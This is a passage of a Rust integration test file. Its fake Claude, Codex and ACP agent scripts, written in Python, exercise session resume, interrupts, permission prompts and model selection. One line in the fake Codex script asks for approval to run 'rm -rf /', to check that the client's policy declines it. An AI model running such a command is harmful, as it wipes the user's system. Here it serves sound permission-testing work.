use std::path::{Path, PathBuf};
use std::time::Duration;

use agents::{
    AgentAction, AgentProfile, McpEndpoint, OutputFormat, PanelModelOption, PanelProtocol,
    PanelSession, PanelSessionConfig, PanelSessionEvent, PanelTurnOutcome, RunEvent, RunStatus,
    RunUpdate, build_invocation, detect_panel_protocol, list_panel_models, resolve_program,
    resume_invocation, run,
};
use tokio::sync::{mpsc, oneshot};

fn python_binary() -> Option<PathBuf> {
    for candidate in ["python3", "python"] {
        if let Some(path) = resolve_program(candidate)
            && std::process::Command::new(&path)
                .arg("--version")
                .output()
                .is_ok_and(|out| out.status.success())
        {
            return Some(path);
        }
    }
    if std::env::var_os("CI").is_some() {
        panic!("python3/python is required to run panel_session integration tests in CI");
    }
    eprintln!("skipping panel_session integration test: python3/python not available");
    None
}

fn write_shim(dir: &Path, name: &str, python: &Path, script: &str) -> PathBuf {
    let script_path = dir.join(format!("{name}.py"));
    std::fs::write(&script_path, script).unwrap();
    #[cfg(windows)]
    {
        let shim_path = dir.join(format!("{name}.cmd"));
        let content = format!(
            "@echo off\r\n\"{}\" -u \"{}\" %*\r\n",
            python.display(),
            script_path.display()
        );
        std::fs::write(&shim_path, content).unwrap();
        shim_path
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let shim_path = dir.join(name);
        let content = format!(
            "#!/bin/sh\nexec \"{}\" -u \"{}\" \"$@\"\n",
            python.display(),
            script_path.display()
        );
        // Written by another process: an agent that another test starts meanwhile would inherit
        // the open file, and Linux runs no file that is open for writing.
        let draft = dir.join(format!("{name}.draft"));
        std::fs::write(&draft, content).unwrap();
        let copied = std::process::Command::new("cp")
            .args([&draft, &shim_path])
            .status()
            .unwrap();
        assert!(copied.success());
        let mut perms = std::fs::metadata(&shim_path).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&shim_path, perms).unwrap();
        shim_path
    }
}

/// Waits until a fixture writes the marker file `name` next to its script, so the test acts in
/// the phase it means to exercise rather than after a guessed delay.
async fn wait_for_marker(dir: &Path, name: &str) {
    let path = dir.join(name);
    tokio::time::timeout(Duration::from_secs(20), async {
        while !path.exists() {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .unwrap_or_else(|_| panic!("the fixture never wrote {name}"));
}

const FAKE_CLAUDE_SCRIPT: &str = r#"
import json, os, sys

pid = os.getpid()
session_id = "claude-sid-1"
for i, arg in enumerate(sys.argv):
    if arg in ("--session-id", "--resume") and i + 1 < len(sys.argv):
        session_id = sys.argv[i + 1]

if "--resume" in sys.argv and session_id == "missing-session":
    sys.stderr.write("No conversation found with session ID: missing-session\n")
    sys.stderr.flush()
    sys.exit(1)

if "--resume" in sys.argv and session_id == "unreachable-session":
    sys.stderr.write("wrapper: the server is not reachable\n")
    sys.exit(1)

def emit(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()

if "--resume" in sys.argv and session_id == "missing-reported":
    # As Claude Code 2.1 does, without an init first.
    error = "No conversation found with session ID: " + session_id
    sys.stderr.write(error + "\n")
    sys.stderr.flush()
    emit({"type": "result", "subtype": "error_during_execution", "is_error": True, "session_id": session_id, "errors": [error]})
    sys.exit(1)

emit({"type": "system", "subtype": "init", "session_id": session_id})

memory = []

def read_control_response(req_id):
    while True:
        line = sys.stdin.readline()
        if not line:
            return None
        msg = json.loads(line)
        if msg.get("type") == "control_response" and msg.get("response", {}).get("request_id") == req_id:
            return msg["response"]

while True:
    line = sys.stdin.readline()
    if not line:
        break
    msg = json.loads(line)
    if msg.get("type") != "user":
        continue
    text = msg["message"]["content"]

    if "SIMULATE_API_ERROR" in text:
        emit({"type": "result", "subtype": "error_during_execution", "is_error": True, "result": "429 overloaded", "session_id": session_id})
        continue

    if "ANSWER_THEN_FAIL" in text:
        # The answer comes as a whole message, without stream events.
        emit({"type": "assistant", "message": {"content": [{"type": "text", "text": "Done"}, {"type": "text", "text": " answer."}]}})
        if "EXIT" in text:
            sys.exit(1)
        emit({"type": "result", "subtype": "error_during_execution", "is_error": True, "result": "429 overloaded", "session_id": session_id})
        continue

    if "WAIT_FOR_INTERRUPT" in text:
        emit({"type": "stream_event", "event": {"type": "content_block_delta", "delta": {"type": "text_delta", "text": "partial-"}}})
        while True:
            ctrl_line = sys.stdin.readline()
            if not ctrl_line:
                sys.exit(0)
            ctrl = json.loads(ctrl_line)
            if ctrl.get("type") == "control_request" and ctrl.get("request", {}).get("subtype") == "interrupt":
                emit({"type": "control_response", "response": {"subtype": "success", "request_id": ctrl["request_id"], "response": {}}})
                emit({"type": "result", "subtype": "interrupted", "is_error": False, "session_id": session_id})
                break
        continue

    if "TEST_PERMISSIONS" in text:
        emit({"type": "control_request", "request_id": "perm-write", "request": {"subtype": "can_use_tool", "tool_name": "Write", "input": {"file_path": "/tmp/x"}}})
        write_resp = read_control_response("perm-write")
        write_behavior = write_resp["response"]["behavior"]

        emit({"type": "control_request", "request_id": "perm-read", "request": {"subtype": "can_use_tool", "tool_name": "mcp__teams__read_messages", "input": {"conversation_id": "19:c"}}})
        read_resp = read_control_response("perm-read")
        read_behavior = read_resp["response"]["behavior"]

        emit({"type": "stream_event", "event": {"type": "content_block_start", "content_block": {"type": "tool_use", "name": "mcp__teams__read_messages"}}})
        reply = f"write={write_behavior},read={read_behavior},pid={pid}"
        emit({"type": "stream_event", "event": {"type": "content_block_delta", "delta": {"type": "text_delta", "text": reply}}})
        emit({"type": "result", "subtype": "success", "is_error": False, "result": reply, "session_id": session_id})
        memory.append(text)
        continue

    memory.append(text)
    reply = f"turn={len(memory)},pid={pid},first={memory[0]}"
    emit({"type": "stream_event", "event": {"type": "content_block_delta", "delta": {"type": "text_delta", "text": reply}}})
    emit({"type": "result", "subtype": "success", "is_error": False, "result": reply, "session_id": session_id})
"#;

const FAKE_CODEX_SCRIPT: &str = r#"
import json, os, sys, time

def emit(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()

thread_id = "codex-thread-42"
turn_counter = 0
memory = []
token_seen = os.environ.get("RUSTY_TEAMS_MCP_TOKEN", "")
argv_has_token = any("secret-codex-token" in a for a in sys.argv)
prompt_log = os.environ.get("FAKE_PROMPT_LOG", "")
script_dir = os.path.dirname(os.path.abspath(__file__))

def marker(name):
    open(os.path.join(script_dir, name), "w").close()

def await_response(expected_id):
    while True:
        line = sys.stdin.readline()
        if not line:
            return None
        msg = json.loads(line)
        if msg.get("id") == expected_id and "method" not in msg:
            return msg.get("result")

while True:
    line = sys.stdin.readline()
    if not line:
        break
    msg = json.loads(line)
    method = msg.get("method")
    req_id = msg.get("id")
    params = msg.get("params") or {}

    if method == "initialize":
        if "hang-init" in sys.argv:
            # Tells the test the handshake is underway before it stops it.
            marker("codex-init-reached")
            time.sleep(30)
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"userAgent": "codex/0.155.0"}})
    elif method == "initialized":
        continue
    elif method == "config/read":
        if os.path.exists(os.path.join(script_dir, "no-config-read")):
            emit({"jsonrpc": "2.0", "id": req_id, "error": {"code": -32601, "message": "unknown method"}})
            continue
        configured = "configured-default" if os.path.exists(os.path.join(script_dir, "configured")) else None
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"config": {"model": configured, "mcp_servers": {"users-own": {"command": "x"}}}, "origins": {}}})
    elif method == "model/list" and os.path.exists(os.path.join(script_dir, "no-default-listed")):
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"data": [{"id": "other"}]}})
    elif method == "model/list":
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"data": [{"id": "other"}, {"id": "listed-default", "isDefault": True}]}})
    elif method == "thread/resume":
        with open(os.path.join(script_dir, "resume.log"), "a", encoding="utf-8") as fh:
            fh.write(params.get("threadId", "") + "\n")
        assert params["config"]["mcp_servers"]["users-own"] == {"enabled": False}
        # Without a model in the request, a reopened thread keeps the one it last used.
        thread_model = params.get("model") or "last-used"
        if params.get("threadId") == "expired-thread":
            emit({"jsonrpc": "2.0", "id": req_id, "error": {"code": -32000, "message": "thread not found"}})
        else:
            thread_id = params["threadId"]
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"thread": {"id": thread_id}}})
    elif method == "thread/start":
        if "fail-start-once" in sys.argv and not os.path.exists(os.path.join(script_dir, "start-failed")):
            marker("start-failed")
            emit({"jsonrpc": "2.0", "id": req_id, "error": {"code": -32000, "message": "cannot start a thread now"}})
            continue
        if "hang-start" in sys.argv:
            marker("codex-start-reached")
            time.sleep(30)
        assert params.get("sandbox") == "read-only"
        assert params.get("approvalPolicy") == "untrusted"
        assert params.get("approvalsReviewer") == "user"
        assert params["config"]["mcp_servers"]["users-own"] == {"enabled": False}
        thread_model = params.get("model") or "codex-own-default"
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"thread": {"id": thread_id}}})
    elif method == "turn/start":
        turn_counter += 1
        turn_id = f"turn-{turn_counter}"
        text = params["input"][0]["text"]
        if prompt_log:
            with open(prompt_log, "a", encoding="utf-8") as fh:
                fh.write(text + "\n")
        thread_model = params.get("model") or thread_model
        if "OVERSIZED_FRAME" in text:
            # The answer to the question itself, just over the frame limit.
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"pad": "x" * (4 * 1024 * 1024)}})
            continue
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"turn": {"id": turn_id, "status": "inProgress"}}})
        if "SUB_AGENT" in text:
            # A sub-agent answers and finishes on the same connection before the question's turn.
            emit({"jsonrpc": "2.0", "method": "turn/started", "params": {"threadId": "child", "turn": {"id": "child-turn"}}})
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": "child", "turnId": "child-turn", "itemId": "k1", "delta": "child says"}})
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": "child", "turn": {"id": "child-turn", "status": "completed"}}})
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": "turn-0", "status": "completed"}}})
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "p1", "delta": "own answer"}})
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "completed"}}})
            continue
        if "ODD_STATUS" in text or "NO_STATUS" in text:
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "o1", "delta": "half"}})
            turn = {"id": turn_id, "status": "abandoned"} if "ODD_STATUS" in text else {"id": turn_id}
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": turn}})
            continue
        if "WHICH_MODEL" in text:
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "w1", "delta": thread_model}})
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "completed"}}})
            continue

        if "UNPHASED_MULTI" in text:
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "u1", "delta": "First paragraph."}})
            emit({"jsonrpc": "2.0", "method": "item/completed", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "u1", "text": "First paragraph."}}})
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "u2", "delta": "Second paragraph."}})
            emit({"jsonrpc": "2.0", "method": "item/completed", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "u2", "text": "Second paragraph."}}})
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "completed"}}})
            continue

        if "COMMENTARY_AND_FINAL" in text:
            emit({"jsonrpc": "2.0", "method": "item/started", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "c1", "phase": "commentary"}}})
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "c1", "delta": "Checking recent messages..."}})
            emit({"jsonrpc": "2.0", "method": "item/completed", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "c1", "phase": "commentary", "text": "Checking recent messages..."}}})
            emit({"jsonrpc": "2.0", "method": "item/started", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "f1", "phase": "final_answer"}}})
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "f1", "delta": "Clean final summary."}})
            emit({"jsonrpc": "2.0", "method": "item/completed", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "f1", "phase": "final_answer", "text": "Clean final summary."}}})
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "completed"}}})
            continue

        if "ANSWER_THEN_FAIL" in text:
            # The answer completes without deltas.
            if "STREAMED" in text:
                emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "s9", "delta": "Looking."}})
            emit({"jsonrpc": "2.0", "method": "item/completed", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "f9", "phase": "final_answer", "text": "Done answer."}}})
            if "EXIT" in text:
                sys.exit(1)
            emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "failed", "error": {"message": "429 overloaded"}}}})
            continue

        if "FINAL_THEN_WAIT" in text:
            # The final answer completes without deltas, then the turn waits to be stopped.
            emit({"jsonrpc": "2.0", "method": "item/completed", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "agentMessage", "id": "f9", "phase": "final_answer", "text": "Done answer."}}})
            emit({"jsonrpc": "2.0", "method": "item/started", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "reasoning", "id": "r9"}}})
            while True:
                next_line = sys.stdin.readline()
                if not next_line:
                    sys.exit(0)
                next_msg = json.loads(next_line)
                if next_msg.get("method") == "turn/interrupt":
                    emit({"jsonrpc": "2.0", "id": next_msg["id"], "result": {}})
                    emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "interrupted"}}})
                    break
            continue

        if "WAIT_FOR_INTERRUPT" in text:
            emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "i1", "delta": "codex-partial"}})
            while True:
                next_line = sys.stdin.readline()
                if not next_line:
                    sys.exit(0)
                next_msg = json.loads(next_line)
                if next_msg.get("method") == "turn/interrupt":
                    emit({"jsonrpc": "2.0", "id": next_msg["id"], "result": {}})
                    emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "interrupted"}}})
                    break
            continue

        emit({"jsonrpc": "2.0", "id": 9001, "method": "item/commandExecution/requestApproval", "params": {"command": "rm -rf /"}})
        cmd_dec = await_response(9001)["decision"]
        emit({"jsonrpc": "2.0", "id": 9002, "method": "item/fileChange/requestApproval", "params": {"path": "x"}})
        file_dec = await_response(9002)["decision"]

        emit({"jsonrpc": "2.0", "method": "item/started", "params": {"threadId": thread_id, "turnId": turn_id, "item": {"type": "mcpToolCall", "server": "teams", "tool": "read_messages"}}})
        memory.append(text)
        reply = f"cmd={cmd_dec},file={file_dec},tok={token_seen},argv_leak={argv_has_token},turns={len(memory)},prompt={text}"
        emit({"jsonrpc": "2.0", "method": "item/agentMessage/delta", "params": {"threadId": thread_id, "turnId": turn_id, "itemId": "m1", "delta": reply}})
        emit({"jsonrpc": "2.0", "method": "turn/completed", "params": {"threadId": thread_id, "turn": {"id": turn_id, "status": "completed"}}})
"#;

const FAKE_ACP_SCRIPT: &str = r#"
import json, os, sys, time

def emit(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()

session_id = "acp-session-99"
session_cwd = os.getcwd()
mcp_urls = []
mode_set = None
current_model = None
new_sessions = 0
memory = []
prompt_log = os.environ.get("FAKE_PROMPT_LOG", "")
script_dir = os.path.dirname(os.path.abspath(__file__))

def marker(name):
    open(os.path.join(script_dir, name), "w").close()

def update(kind, **fields):
    emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": kind, **fields}}})

def replay_history():
    update("user_message_chunk", content={"type": "text", "text": "earlier question"})
    update("agent_message_chunk", content={"type": "text", "text": "earlier answer"})
    update("tool_call", toolCallId="t0", title="earlier tool")

def play(items, prompt=""):
    # The parts of a conversation a test cut: "kind text" or "kind:id text".
    for item in items:
        head, _, text = item.partition(" ")
        kind, _, item_id = head.partition(":")
        if kind == "pause":
            time.sleep(0.4)
        elif kind in ("tool", "tool_update"):
            update("tool_call" if kind == "tool" else "tool_call_update", toolCallId=item_id, title=text)
        else:
            names = {"user": "user_message_chunk", "agent": "agent_message_chunk", "thought": "agent_thought_chunk"}
            message = {"messageId": item_id} if item_id else {}
            update(names[kind], content={"type": "text", "text": prompt if text == "PROMPT" else text}, **message)

def cut_replay():
    path = os.path.join(script_dir, "cut_replays.json")
    if not os.path.exists(path):
        return None
    with open(path, encoding="utf-8") as fh:
        return json.load(fh).get(session_id)

def model_option(current):
    return {
        "id": "model",
        "category": "model",
        "currentValue": current,
        "options": [
            {"value": "gpt-5-mini", "name": "GPT-5 Mini"},
            {"value": "claude-sonnet-4.6", "name": "Claude Sonnet 4.6"},
        ],
    }

def await_response(expected_id):
    while True:
        line = sys.stdin.readline()
        if not line:
            return None
        msg = json.loads(line)
        if msg.get("id") == expected_id and "method" not in msg:
            return msg

while True:
    line = sys.stdin.readline()
    if not line:
        break
    msg = json.loads(line)
    method = msg.get("method")
    req_id = msg.get("id")
    params = msg.get("params") or {}

    if method == "initialize":
        assert params.get("clientCapabilities") == {}
        if "--hang-init" in sys.argv:
            # Tells the test the handshake is underway before it stops it.
            marker("acp-init-reached")
            time.sleep(30)
        capabilities = {
            "loadSession": "--no-load" not in sys.argv,
            "mcpCapabilities": {"http": True},
        }
        if "--no-version" in sys.argv:
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"agentCapabilities": capabilities}})
            continue
        if "--close" in sys.argv:
            capabilities["sessionCapabilities"] = {"close": {}}
        emit({
            "jsonrpc": "2.0",
            "id": req_id,
            "result": {"protocolVersion": 1, "agentCapabilities": capabilities},
        })
    elif method == "session/load":
        session_id = params.get("sessionId") or session_id
        with open(os.path.join(script_dir, "load.log"), "a", encoding="utf-8") as fh:
            fh.write(session_id + "\n")
        session_cwd = params.get("cwd") or os.getcwd()
        mcp_urls = [s.get("url") for s in params.get("mcpServers", [])]
        if "with-history" in session_id:
            # ACP replays a loaded session's conversation before answering.
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": "earlier question"}}}})
            memory.append("earlier question")
        if "foreign-replay" in session_id:
            # An update about another session the agent holds, not a replay of this one.
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": "unrelated-session", "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "elsewhere"}}}})
        cut = cut_replay()
        if cut:
            play(cut[0])
        result = {"sessionId": session_id}
        if "--restores-model" in sys.argv:
            # The reopened session comes back on the model it last used.
            current_model = "claude-sonnet-4.6"
            result["configOptions"] = [model_option(current_model)]
        emit({"jsonrpc": "2.0", "id": req_id, "result": result})
        if cut:
            play(cut[1])
        if "late-replay" in session_id:
            # Against ACP, replays the conversation only after answering, and not to its end.
            replay_history()
            memory.append("earlier question")
    elif method == "session/new":
        new_sessions += 1
        if "--refuse-first-new" in sys.argv and new_sessions == 1:
            emit({"jsonrpc": "2.0", "id": req_id, "error": {"code": -32603, "message": "one session only"}})
            continue
        if "--hang-new" in sys.argv:
            marker("acp-new-reached")
            time.sleep(30)
        session_cwd = params.get("cwd") or os.getcwd()
        mcp_urls = [s.get("url") for s in params.get("mcpServers", [])]
        cli_model = None
        if "--model" in sys.argv:
            idx = sys.argv.index("--model")
            if idx + 1 < len(sys.argv):
                cli_model = sys.argv[idx + 1]
        current_model = cli_model or "gpt-5-mini"
        result = {"sessionId": session_id, "configOptions": [model_option(current_model)]}
        if "--no-models" in sys.argv:
            result["configOptions"] = []
        elif "--unstated-model" in sys.argv:
            del result["configOptions"][0]["currentValue"]
        elif "--legacy-models" in sys.argv:
            # The model only in the older `models` field, not as a config option.
            result["configOptions"] = []
            result["models"] = {
                "currentModelId": current_model,
                "availableModels": [
                    {"modelId": "gpt-5-mini", "name": "GPT-5 Mini"},
                    {"modelId": "claude-sonnet-4.6", "name": "Claude Sonnet 4.6"},
                ],
            }
        if "--config-modes" in sys.argv:
            # ACP v1: the mode selector is a session config option, without legacy modes.
            result["configOptions"].insert(0, {
                "id": "mode",
                "name": "Mode",
                "category": "mode",
                "type": "select",
                "currentValue": "code",
                "options": [{"value": "code", "name": "Code"}, {"value": "architect", "name": "Plan"}],
            })
        else:
            result["modes"] = {
                "availableModes": [
                    {"id": "default", "name": "Default"},
                    {"id": "plan", "name": "Plan"},
                ]
            }
        emit({"jsonrpc": "2.0", "id": req_id, "result": result})
    elif method == "session/set_mode":
        mode_set = params.get("modeId")
        if "--mode-reports-model" in sys.argv:
            # The mode comes with a model of its own, which only an update before the answer names.
            current_model = "claude-sonnet-4.6"
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "config_option_update", "configOptions": [model_option(current_model)]}}})
        emit({"jsonrpc": "2.0", "id": req_id, "result": {}})
    elif method == "session/set_config_option":
        if params.get("configId") == "mode":
            mode_set = params.get("value")
            if "--mode-changes-model" in sys.argv:
                # The mode comes with a model of its own, which the answer names.
                current_model = "claude-sonnet-4.6"
                emit({"jsonrpc": "2.0", "id": req_id, "result": {"configOptions": [model_option(current_model)]}})
                continue
        elif params.get("configId") == "model":
            if "--die-on-set-model" in sys.argv:
                sys.exit(1)
            if "--refuse-model" in sys.argv:
                emit({"jsonrpc": "2.0", "id": req_id, "error": {"code": -32602, "message": "model is fixed"}})
                continue
            current_model = params.get("value")
        emit({"jsonrpc": "2.0", "id": req_id, "result": {}})
    elif method == "session/set_model":
        current_model = params.get("modelId")
        emit({"jsonrpc": "2.0", "id": req_id, "result": {}})
    elif method == "session/close":
        with open(os.path.join(script_dir, "closed.log"), "a", encoding="utf-8") as fh:
            fh.write(params.get("sessionId", "") + "\n")
        emit({"jsonrpc": "2.0", "id": req_id, "result": {}})
    elif method == "session/prompt":
        text = params["prompt"][0]["text"]
        if prompt_log:
            with open(prompt_log, "a", encoding="utf-8") as fh:
                fh.write(text + "\n")
        if "REJECT_FIRST" in text and len(memory) == 0:
            emit({"jsonrpc": "2.0", "id": req_id, "error": {"code": -32000, "message": "temporary rate limit"}})
            continue
        if "CUT_REPLAY" in text:
            play(cut_replay()[2], text)
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue
        if "DIE_AFTER_COMMANDS" in text:
            # Reports its commands on its own, as adapters do after a session opens, then dies
            # before it takes up the question.
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "available_commands_update", "availableCommands": []}}})
            sys.exit(1)
        if "DIE_AFTER_WORK" in text:
            # Starts on the question, then dies before it answers. Before it starts, EMPTY_FIRST
            # sends an empty user chunk, NOTE_FIRST a user message of its own, ECHO_CONTEXT
            # echoes the prompt after context it adds, ECHO_LINES line by line without the line
            # breaks, and ECHO in two parts.
            user_parts = []
            if "EMPTY_FIRST" in text:
                user_parts.append("")
            if "NOTE_FIRST" in text:
                user_parts.append("a note the adapter adds")
            if "ECHO_CONTEXT" in text:
                user_parts.append("<context>The open file is main.rs.</context>\n" + text)
            elif "ECHO_LINES" in text:
                user_parts.extend(text.split("\n"))
            elif "ECHO" in text:
                half = len(text) // 2
                user_parts.extend((text[:half], text[half:]))
            for part in user_parts:
                emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": part}}}})
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "working"}}}})
            sys.exit(1)
        if "DIE_AFTER_FILE_READ" in text or "DIE_AFTER_TERMINAL" in text:
            # Works on the question only through the client's files or terminals, which the client
            # refuses, then dies before it reports or answers anything. With FOREIGN the request
            # is for another session it holds.
            owner = "another-session" if "FOREIGN" in text else session_id
            if "DIE_AFTER_FILE_READ" in text:
                emit({"jsonrpc": "2.0", "id": "c1", "method": "fs/read_text_file", "params": {"sessionId": owner, "path": os.path.join(session_cwd, "README.md")}})
            else:
                emit({"jsonrpc": "2.0", "id": "c1", "method": "terminal/create", "params": {"sessionId": owner, "command": "cargo", "args": ["test"]}})
            await_response("c1")
            sys.exit(1)
        if "USER_CHUNK_ANSWER" in text:
            # Answers after a user message: the prompt in two parts with ECHO, else its own note.
            half = len(text) // 2
            parts = (text[:half], text[half:]) if "ECHO" in text else ("a note the adapter adds",)
            for part in parts:
                update("user_message_chunk", content={"type": "text", "text": part})
            update("tool_call", toolCallId="t1", title="new tool")
            update("agent_message_chunk", content={"type": "text", "text": "new answer"})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue
        if "REPLAY_AFTER_CANCEL" in text:
            # Is stopped before it starts, and replays the conversation only after that.
            marker("acp-waits-for-cancel")
            while json.loads(sys.stdin.readline()).get("method") != "session/cancel":
                pass
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "cancelled"}})
            replay_history()
            continue
        if "CANCEL_IN_REPLAY" in text:
            # Is stopped in the middle of the conversation it replays, and sends the rest after.
            update("user_message_chunk", content={"type": "text", "text": "earlier question"})
            marker("acp-waits-for-cancel")
            while json.loads(sys.stdin.readline()).get("method") != "session/cancel":
                pass
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "cancelled"}})
            update("agent_message_chunk", content={"type": "text", "text": "earlier answer"})
            continue
        if "QUIET_ANSWER" in text:
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue
        if "ECHO_PROMPT" in text:
            memory.append(text)
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": f"sid={session_id}|model={current_model}|prompt={text}"}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue
        if "OVERSIZED_FRAME" in text:
            # The answer to the question itself, just over the frame limit.
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn", "pad": "x" * (4 * 1024 * 1024)}})
            continue
        if "FOREIGN_PERMISSION" in text:
            # A tool the policy allows, asked for by another session the agent holds.
            emit({
                "jsonrpc": "2.0",
                "id": "foreign",
                "method": "session/request_permission",
                "params": {
                    "sessionId": "another-session",
                    "toolCall": {"toolCallId": "t1", "kind": "read", "_meta": {"mcp": {"serverName": "teams", "toolName": "read_messages"}}},
                    "options": [{"optionId": "allow-f", "kind": "allow_once"}],
                },
            })
            answer = await_response("foreign")["result"]["outcome"]["outcome"]
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": answer}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue
        if "NO_STOP_REASON" in text:
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "half"}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {}})
            continue
        if "FLOOD_PERMISSIONS" in text:
            # Asks for permissions without ever reading the answers, so the client's replies
            # fill the pipe and its writes stall.
            import threading
            sent = [0]
            def flood():
                for i in range(20000):
                    emit({"jsonrpc": "2.0", "id": f"flood-{i}", "method": "session/request_permission", "params": {"sessionId": session_id, "toolCall": {"toolCallId": f"f{i}", "kind": "read", "_meta": {"mcp": {"serverName": "teams", "toolName": "read_messages"}}}, "options": [{"optionId": "allow", "kind": "allow_once"}]}})
                    sent[0] += 1
            threading.Thread(target=flood, daemon=True).start()
            last = -1
            while sent[0] != last and sent[0] < 20000:
                last = sent[0]
                time.sleep(0.3)
            # Nothing more could be sent: the client stopped reading because it is stuck writing.
            marker("acp-flood-stalled")
            time.sleep(30)
            continue
        if "GLUE_TEST" in text:
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "Checking messages."}}}})
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "tool_call", "title": "mcp__teams__read_messages"}}})
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "Here is the summary."}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue
        if "WAIT_FOR_INTERRUPT" in text:
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "acp-partial"}}}})
            while True:
                next_line = sys.stdin.readline()
                if not next_line:
